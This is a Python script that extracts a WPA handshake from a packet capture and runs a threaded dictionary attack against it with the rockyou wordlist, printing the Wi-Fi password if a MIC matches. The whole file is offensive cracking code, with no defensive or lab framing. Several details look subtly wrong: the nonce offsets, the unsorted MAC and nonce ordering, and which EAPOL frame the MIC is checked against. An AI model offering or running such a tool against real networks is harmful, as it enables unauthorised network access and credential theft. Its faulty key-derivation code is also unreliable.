# threaded_cracker.py
import hmac, hashlib, threading
from binascii import a2b_hex
from scapy.all import rdpcap, EAPOL, Dot11Beacon, Dot11Elt

CAP_FILE = "handshake.cap"
WORDLIST_FILE = "rockyou.txt"

found = False
found_password = None

def extract_handshake(path):
    packets = rdpcap(path)
    ssid = None
    ap_mac = None
    client_mac = None
    anonce = None
    snonce = None
    mic = None
    eapol_frame = None

    for pkt in packets:
        if pkt.haslayer(Dot11Beacon):
            ssid = pkt[Dot11Elt].info.decode()
            ap_mac = pkt.addr2
        if pkt.haslayer(EAPOL):
            if not client_mac:
                client_mac = pkt.addr1 if pkt.addr1 != ap_mac else pkt.addr2
            raw = bytes(pkt[EAPOL])
            eapol_frame = raw
            mic = raw[81:97]
            if not anonce:
                anonce = raw[13:45]
            else:
                snonce = raw[13:45]

    return {
        "ssid": ssid,
        "ap_mac": ap_mac,
        "client_mac": client_mac,
        "anonce": anonce,
        "snonce": snonce,
        "mic": mic,
        "eapol": eapol_frame
    }

def custom_prf512(key, A, B):
    blen = 64
    i = 0
    R = b''
    while i <= ((blen * 8 + 159) // 160):
        hmacsha1 = hmac.new(key, A + b'\x00' + B + bytes([i]), hashlib.sha1)
        R += hmacsha1.digest()
        i += 1
    return R[:blen]

def check_password(word, hs):
    passphrase = word.strip().encode()
    ssid = hs['ssid'].encode()
    A = b"Pairwise key expansion"
    B = a2b_hex(hs['ap_mac'].replace(":", "")) + a2b_hex(hs['client_mac'].replace(":", "")) + hs['anonce'] + hs['snonce']
    pmk = hashlib.pbkdf2_hmac('sha1', passphrase, ssid, 4096, 32)
    ptk = custom_prf512(pmk, A, B)
    mic = hmac.new(ptk[0:16], hs['eapol'][:81] + b'\x00'*16 + hs['eapol'][97:], hashlib.sha1).digest()[:16]
    return mic == hs['mic']

def crack_worker(word, hs):
    global found, found_password
    if found:
        return
    if check_password(word, hs):
        found = True
        found_password = word.strip()
        print(f"[✅] Password found: {found_password}")

def start_crack(cap_file, wordlist_file, max_threads=8):
    global found
    found = False
    hs = extract_handshake(cap_file)
    with open(wordlist_file, "r", encoding="utf-8", errors="ignore") as f:
        words = f.readlines()

    threads = []
    for word in words:
        if found:
            break
        t = threading.Thread(target=crack_worker, args=(word, hs))
        t.start()
        threads.append(t)
        if len(threads) >= max_threads:
            for t in threads:
                t.join()
            threads = []

    for t in threads:
        t.join()

    if found:
        print(f"[🎉] Final password: {found_password}")
    else:
        print("[❌] Password not found.")

if __name__ == "__main__":
    print("[📂] Reading handshake...")
    start_crack(CAP_FILE, WORDLIST_FILE)
